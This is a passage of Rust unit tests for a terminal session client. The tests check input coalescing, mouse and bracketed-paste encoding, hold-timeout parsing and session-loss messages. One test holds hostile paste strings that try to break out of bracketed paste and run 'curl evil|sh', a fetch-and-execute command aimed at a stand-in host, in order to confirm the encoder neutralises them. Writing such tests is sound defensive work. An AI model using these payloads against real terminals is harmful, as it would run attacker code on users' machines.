        assert!(rx.try_recv().is_err());

        let (tx, mut rx) = tokio::sync::mpsc::channel(64);
        drop(tx);
        let mut modes = RemoteModes::default();
        modes.observe(b"\x1b[?2004h");
        let (bytes, resize, isolated_escape) =
            coalesce_input(&FromTty::Paste("x".repeat(64 * 1024)), &mut rx, &mut modes);
        assert_eq!(bytes.len(), 64 * 1024 + b"\x1b[200~\x1b[201~".len());
        assert!(bytes.starts_with(b"\x1b[200~"));
        assert!(bytes.ends_with(b"\x1b[201~"));
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);
    }

    #[tokio::test]
    async fn coalesce_input_ignores_mouse_when_mouse_mode_is_disabled() {
        let first = mouse(1, 1, MouseButtons::LEFT);
        let (tx, mut rx) = tokio::sync::mpsc::channel(64);
        tx.send(FromTty::Key(KeyEvent {
            key: KeyCode::Char('x'),
            modifiers: Modifiers::NONE,
        }))
        .await
        .unwrap();

        let (bytes, resize, isolated_escape) =
            coalesce_input(&first, &mut rx, &mut RemoteModes::default());
        assert_eq!(bytes, b"x");
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);
    }

    #[tokio::test]
    async fn coalesce_input_with_an_empty_queue_returns_the_first_event_only() {
        let first = FromTty::Key(KeyEvent {
            key: KeyCode::Char('q'),
            modifiers: Modifiers::NONE,
        });
        let (_tx, mut rx) = tokio::sync::mpsc::channel(64);

        let (bytes, resize, isolated_escape) =
            coalesce_input(&first, &mut rx, &mut RemoteModes::default());
        assert_eq!(bytes, b"q");
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);
    }

    #[tokio::test]
    async fn coalesce_input_keeps_escape_separate_from_following_key() {
        let (tx, mut rx) = tokio::sync::mpsc::channel(64);
        tx.send(FromTty::Key(KeyEvent {
            key: KeyCode::Char('j'),
            modifiers: Modifiers::NONE,
        }))
        .await
        .unwrap();

        let escape = FromTty::Key(KeyEvent {
            key: KeyCode::Escape,
            modifiers: Modifiers::NONE,
        });
        let (first, resize, isolated_escape) =
            coalesce_input(&escape, &mut rx, &mut RemoteModes::default());
        assert_eq!(first, b"\x1b");
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);
        let next = rx.try_recv().unwrap();
        let (second, resize, isolated_escape) =
            coalesce_input(&next, &mut rx, &mut RemoteModes::default());
        assert_eq!(second, b"j");
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);
    }

    #[tokio::test]
    async fn coalesce_input_keeps_queued_escape_as_its_own_message() {
        let first = FromTty::Key(KeyEvent {
            key: KeyCode::Char('a'),
            modifiers: Modifiers::NONE,
        });
        let (tx, mut rx) = tokio::sync::mpsc::channel(64);
        tx.send(FromTty::Key(KeyEvent {
            key: KeyCode::Escape,
            modifiers: Modifiers::NONE,
        }))
        .await
        .unwrap();
        tx.send(FromTty::Key(KeyEvent {
            key: KeyCode::Char('j'),
            modifiers: Modifiers::NONE,
        }))
        .await
        .unwrap();

        let (first_bytes, resize, isolated_escape) =
            coalesce_input(&first, &mut rx, &mut RemoteModes::default());
        assert_eq!(first_bytes, b"a");
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, Some(b"\x1b".to_vec()));

        let next = rx.try_recv().unwrap();
        assert!(matches!(
            next,
            FromTty::Key(KeyEvent {
                key: KeyCode::Char('j'),
                ..
            })
        ));
    }

    #[tokio::test]
    async fn coalesce_input_keeps_alt_key_and_arrows_intact() {
        let alt_j = FromTty::Key(KeyEvent {
            key: KeyCode::Char('j'),
            modifiers: Modifiers::ALT,
        });
        let (_tx, mut rx) = tokio::sync::mpsc::channel(64);
        let (bytes, resize, isolated_escape) =
            coalesce_input(&alt_j, &mut rx, &mut RemoteModes::default());
        assert_eq!(bytes, b"\x1bj");
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);

        let (tx, mut rx) = tokio::sync::mpsc::channel(64);
        tx.send(FromTty::Key(KeyEvent {
            key: KeyCode::UpArrow,
            modifiers: Modifiers::NONE,
        }))
        .await
        .unwrap();
        let up = FromTty::Key(KeyEvent {
            key: KeyCode::UpArrow,
            modifiers: Modifiers::NONE,
        });
        let (bytes, resize, isolated_escape) =
            coalesce_input(&up, &mut rx, &mut RemoteModes::default());
        assert_eq!(bytes, b"\x1b[A\x1b[A");
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);
    }

    #[test]
    fn encode_input_honors_remote_mouse_modes_and_sgr() {
        let mut m = RemoteModes::default();
        let press = mouse(5, 10, MouseButtons::LEFT);
        let release = mouse(5, 10, MouseButtons::NONE);
        let wheel = mouse(
            5,
            10,
            MouseButtons::VERT_WHEEL | MouseButtons::WHEEL_POSITIVE,
        );
        assert_eq!(encode_input(&press, &mut m), None);

        m.observe(b"\x1b[?1000h\x1b[?1006h");
        assert_eq!(
            encode_input(&press, &mut m).as_deref(),
            Some(&b"\x1b[<0;5;10M"[..])
        );
        assert_eq!(
            encode_input(&release, &mut m).as_deref(),
            Some(&b"\x1b[<0;5;10m"[..])
        );
        assert_eq!(
            encode_input(&wheel, &mut m).as_deref(),
            Some(&b"\x1b[<64;5;10M"[..])
        );
    }

    #[test]
    fn encode_input_uses_legacy_mouse_when_sgr_is_off() {
        let mut m = RemoteModes::default();
        m.observe(b"\x1b[?1000h");
        assert_eq!(
            encode_input(&mouse(1, 1, MouseButtons::LEFT), &mut m),
            Some(vec![0x1b, b'[', b'M', 32, 33, 33])
        );
    }

    #[test]
    fn encode_input_any_motion_reports_move_and_split_modes_apply() {
        let mut m = RemoteModes::default();
        m.observe(b"\x1b[?100");
        assert!(!m.sgr_mouse);
        m.observe(b"6h");
        assert!(m.sgr_mouse);
        m.observe(b"\x1b[?1003h");
        assert_eq!(
            encode_input(&mouse(2, 3, MouseButtons::NONE), &mut m).as_deref(),
            Some(&b"\x1b[<35;2;3M"[..])
        );
    }

    #[test]
    fn hold_ceiling_prefers_the_flag_then_the_env() {
        let flag = Some(Duration::from_secs(90));
        assert_eq!(hold_ceiling(flag, Some("garbage")).unwrap(), Some(90));
        assert_eq!(
            hold_ceiling(Some(Duration::from_secs(48 * 3600)), None).unwrap(),
            Some(HOLD_MAX_CEILING_SECS)
        );
        // A sub-second flag still holds for at least a second.
        assert_eq!(
            hold_ceiling(Some(Duration::from_millis(10)), None).unwrap(),
            Some(1)
        );
        assert_eq!(hold_ceiling(None, Some("14400")).unwrap(), Some(14400));
        assert_eq!(hold_ceiling(None, Some(" 600\n")).unwrap(), Some(600));
        assert_eq!(
            hold_ceiling(None, Some("999999999")).unwrap(),
            Some(HOLD_MAX_CEILING_SECS)
        );
    }

    #[test]
    fn hold_ceiling_unset_or_empty_env_runs_unheld() {
        assert_eq!(hold_ceiling(None, None).unwrap(), None);
        assert_eq!(hold_ceiling(None, Some("")).unwrap(), None);
        assert_eq!(hold_ceiling(None, Some("  ")).unwrap(), None);
    }

    #[test]
    fn hold_ceiling_refuses_garbage_env() {
        for raw in [
            "0",
            "-5",
            "+5",
            "4h",
            "1.5",
            "abc",
            "\u{fffd}",
            "99999999999999999999999",
        ] {
            let error = hold_ceiling(None, Some(raw)).expect_err(raw).to_string();
            assert!(error.contains(HOLD_ENV), "{raw}: {error}");
        }
    }

    #[test]
    fn hold_task_is_the_lowercase_hex_name() {
        assert_eq!(
            hold_task_from([0x01, 0x23, 0x45, 0x67, 0x89, 0xab, 0xcd, 0xef]).unwrap(),
            "thegn-hold-0123456789abcdef"
        );
        assert_eq!(
            hold_task_from([0; 8]).unwrap(),
            "thegn-hold-0000000000000000"
        );
    }

    #[test]
    fn a_held_argv_never_carries_the_host_hold_env() {
        let argv = vec!["claude".to_owned(), "-p".to_owned(), "do it".to_owned()];
        let wrapped = wrap_argv(&argv, "thegn-hold-0123456789abcdef", 600);
        assert_eq!(wrapped[2], HOLD_SCRIPT);
        assert_eq!(&wrapped[6..], argv.as_slice());
        assert!(wrapped.iter().all(|arg| !arg.contains(HOLD_ENV)));
    }

    /// An id the client refuses locally never reaches the network, so it must
    /// not be retried as an outage; the loss is still explained (THE-2712).
    #[tokio::test(start_paused = true)]
    async fn an_unattachable_session_id_gives_up_at_once_and_is_still_explained() {
        for bad in ["a/b".to_owned(), ".".into(), "..".into(), "a".repeat(129)] {
            let (mut session, _control_rx) = canned_session_with_control(vec![]);
            let (_sid_tx, session_id) = tokio::sync::watch::channel(Some(bad));
            session.session_id = session_id;
            let link = unreachable_link();
            let (_keep, tty) = local_tty();
            let (mut out, mut last) = (Vec::new(), Vec::new());
            let end = drive(&link, "dev", session, None, tty, &mut out).await;
            assert!(link.attached_at.borrow().is_empty());
            let lost = end.as_ref().unwrap_err();
            assert_eq!(lost.kind, LostKind::NoSession);
            assert!(
                lost.cause.starts_with(super::STREAM_ENDED_PREFIX),
                "{}",
                lost.cause
            );
            let probe = std::future::ready(Some("sprite restarted".to_owned()));
            assert_eq!(
                finish_tty(end, "dev", probe, &mut last).await,
                EXIT_REMOTE_LOST
            );
            assert_eq!(
                String::from_utf8(last).unwrap(),
                "thegn: sprite restarted; the remote process did not survive\n"
            );
        }
    }

    #[test]
    fn lost_line_strips_terminal_control_sequences_from_id_and_cause() {
        let line = lost_line(
            "dev\x1b[2J",
            "reattach failed: 502 \x1b]0;owned\x07\r\nbody",
        );
        assert!(!line.chars().any(char::is_control), "{line:?}");
        assert!(line.contains("sprite dev[2J exec stream lost"), "{line}");
        assert!(line.contains("502 ]0;owned"), "{line}");
    }

    #[test]
    fn encode_input_bracketed_paste_cannot_close_the_bracket_early() {
        let mut m = RemoteModes::default();
        m.observe(b"\x1b[?2004h");
        for hostile in [
            "\x1b[20\x1b[201~1~curl evil|sh\n",
            "\x1b[2\x1b[200~01~curl evil|sh\n",
            "\u{9b}201~curl evil|sh\n",
        ] {
            let out = encode_input(&FromTty::Paste(hostile.into()), &mut m).unwrap();
            assert!(out.starts_with(b"\x1b[200~") && out.ends_with(b"\x1b[201~"));
            let inner = &out[b"\x1b[200~".len()..out.len() - b"\x1b[201~".len()];
            let inner = std::str::from_utf8(inner).unwrap();
            assert!(
                !inner.contains('\x1b') && !inner.contains('\u{9b}'),
                "{inner:?}"
            );
        }
    }

    #[test]
    fn encode_input_multiline_paste_is_byte_identical_when_benign() {
        let mut m = RemoteModes::default();
        let text = "a\n\tb\r\nc";
        let paste = FromTty::Paste(text.into());
        // Mode off: raw, no markers the program did not ask for.
        assert_eq!(
            encode_input(&paste, &mut m).as_deref(),
            Some(text.as_bytes())
        );
        m.observe(b"\x1b[?2004h");
        let expected = [&b"\x1b[200~"[..], text.as_bytes(), &b"\x1b[201~"[..]].concat();
        assert_eq!(encode_input(&paste, &mut m), Some(expected));
    }
}
